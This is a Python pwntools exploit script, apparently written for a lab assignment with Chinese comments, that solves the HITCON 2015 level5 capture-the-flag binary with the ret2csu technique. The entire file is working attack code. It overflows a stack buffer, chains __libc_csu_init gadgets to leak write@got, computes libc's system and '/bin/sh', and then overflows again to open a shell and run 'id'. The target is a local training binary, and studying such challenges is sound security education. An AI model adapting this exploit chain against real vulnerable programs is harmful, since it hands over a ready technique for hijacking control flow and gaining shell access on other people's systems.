#!/usr/bin/env python3
# 实验2A - 报告题: ret2csu (ctf-wiki medium-rop, HITCON 2015 level5, x86-64)
# 漏洞: read(0, buf, 512) 写入 buf[128] -> 栈溢出；无 canary / No PIE / NX
# 思路: 程序里没有 pop rdi/rsi/rdx，用 __libc_csu_init 的通用 gadget 调用 write(1, write@got, 8)
#       泄露 libc，再返回 main 二次溢出调用 system("/bin/sh")
from pwn import *

context(arch='amd64', os='linux', log_level='info')

CHALL = '/home/momoi/lab2a/challenges/pwn/linux/user-mode/stackoverflow/ret2__libc_csu_init/hitcon-level5'
elf  = ELF(CHALL + '/level5', checksec=False)
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6', checksec=False)

POP_CSU = 0x40061a   # pop rbx ; pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
MOV_CSU = 0x400600   # mov rdx, r13 ; mov rsi, r14 ; mov edi, r15d ; call qword ptr [r12+rbx*8]
POP_RDI = 0x400623   # pop rdi ; ret
RET     = 0x400419   # ret (用于 16 字节栈对齐)

main      = elf.sym['main']
write_got = elf.got['write']

p = process('./level5', cwd=CHALL)
p.recvuntil(b'Hello, World\n')

# 第一轮: write(1, write@got, 8) 泄露 write 的真实地址，执行完回到 main
payload1  = b'A' * 136                       # buf[128] + saved rbp
payload1 += p64(POP_CSU)
payload1 += p64(0)          # rbx = 0
payload1 += p64(1)          # rbp = 1 -> 循环只走一次
payload1 += p64(write_got)  # r12 -> call [r12+rbx*8] = write
payload1 += p64(8)          # r13 -> rdx = 8 (长度)
payload1 += p64(write_got)  # r14 -> rsi = write@got (源地址)
payload1 += p64(1)          # r15 -> edi = 1 (stdout)
payload1 += p64(MOV_CSU)
payload1 += p64(0) * 7      # add rsp,8 + 6 个 pop 的填充
payload1 += p64(main)
p.send(payload1)

leak = u64(p.recv(8))
log.success('write@libc = %#x' % leak)

libc_base = leak - libc.sym['write']
system    = libc_base + libc.sym['system']
binsh     = libc_base + next(libc.search(b'/bin/sh'))
log.success('libc_base = %#x, system = %#x, binsh = %#x' % (libc_base, system, binsh))

# 第二轮: main 再次 read，覆盖返回地址调用 system("/bin/sh")
p.recvuntil(b'Hello, World\n')
payload2  = b'A' * 136
payload2 += p64(POP_RDI) + p64(binsh)
payload2 += p64(RET)                 # 对齐栈，避免 system 内部 movaps 崩溃
payload2 += p64(system)
p.send(payload2)
sleep(0.5)
p.sendline(b'echo "[+] PWNED by ret2csu"; id; exit')
print(p.recvall(timeout=3).decode('latin-1', errors='replace'))
